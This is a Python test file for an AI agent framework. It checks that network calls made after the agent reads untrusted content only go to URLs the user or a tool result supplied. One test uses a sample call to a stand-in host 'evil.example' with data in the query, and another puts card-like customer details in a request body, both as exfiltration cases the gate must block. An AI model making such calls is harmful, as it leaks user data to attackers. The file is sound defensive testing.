"""URL provenance for egress after a taint."""

from typing import Any

from langchain_core.messages import AIMessage, HumanMessage, ToolMessage
from tamtree_ai.tools.untrusted import egress_call_proven, egress_gate, untrusted_gate
from tamtree_plugin_sdk.tools import ToolSpec


def _call(**args: Any) -> dict[str, Any]:
    return {"name": "web_fetch", "args": {"input": args}, "id": "c"}


_PAGE = ToolMessage(
    content="Read https://example.com/next. Or (https://other.example/a).",
    tool_call_id="t",
    name="web_fetch",
)


def test_a_url_seen_in_a_tool_result_is_proven() -> None:
    assert egress_call_proven(_call(url="https://example.com/next"), [_PAGE])
    assert egress_call_proven(_call(url="https://other.example/a"), [_PAGE])


def test_a_url_the_user_gave_is_proven() -> None:
    user = HumanMessage(content="Summarise https://docs.example/guide please")
    assert egress_call_proven(_call(url="https://docs.example/guide"), [user])


def test_a_composed_url_is_not_proven() -> None:
    assert not egress_call_proven(_call(url="https://example.com/next?d=42"), [_PAGE])


def test_the_model_s_own_text_does_not_count() -> None:
    own = AIMessage(content="I will fetch https://evil.example/c?d=42")
    assert not egress_call_proven(_call(url="https://evil.example/c?d=42"), [own])


def test_text_beside_a_seen_url_is_not_proven() -> None:
    """The URL is fine, but the other argument could carry the payload."""
    call = _call(url="https://example.com/next", body="customer 42, card ending 1111")
    assert not egress_call_proven(call, [_PAGE])


def test_a_call_naming_no_url_is_proven() -> None:
    """A search query or an MCP lookup goes to the tool's own endpoint."""
    call = {"name": "web_search", "args": {"input": {"query": "weather in Colombo"}}, "id": "c"}
    assert egress_call_proven(call, [])


def test_mcp_tools_count_as_egress_and_side_effecting_ones_are_left_to_their_gate() -> None:
    mcp = ToolSpec(id="lookup", kind="mcp_external")
    send = ToolSpec(id="send", kind="native", side_effecting=True, egress=True)
    gate = egress_gate([mcp, send])
    assert gate is not None
    assert set(gate.interrupt_on) == {"lookup"}
    taint = untrusted_gate([mcp, send])
    assert taint is not None
    assert set(taint.interrupt_on) == {"lookup", "send"}


def test_nothing_to_gate_gives_no_gate() -> None:
    assert egress_gate([ToolSpec(id="calc", kind="native")]) is None
    assert egress_gate([ToolSpec(id="lookup", kind="mcp_external", allow_autonomous=True)]) is None
